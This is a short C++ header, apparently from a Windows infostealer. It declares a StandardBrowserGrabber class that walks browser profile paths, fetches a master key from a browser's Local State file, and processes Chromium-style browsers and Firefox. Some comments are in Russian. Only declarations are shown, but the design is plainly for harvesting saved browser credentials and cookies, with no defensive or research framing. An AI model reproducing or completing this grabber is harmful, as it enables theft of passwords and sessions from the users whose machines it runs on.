#ifndef STANDARD_GRABBER_H
#define STANDARD_GRABBER_H

#include <string>
#include <vector>
#include <windows.h>

class StandardBrowserGrabber {
public:
    struct BrowserConfig {
        std::string name;
        std::string path;         // Путь к корню профиля
        std::string userDataRaw;  // Подпапка (например \Default)
    };

    static void grabAll(const std::string& basePath);

private:
    static void processBrowser(const BrowserConfig& config, const std::string& baseOutputDir);
    static std::vector<BYTE> get_master_key(const std::string& localStatePath);
    static void processFirefox(const std::string& baseOutputDir);
};

#endif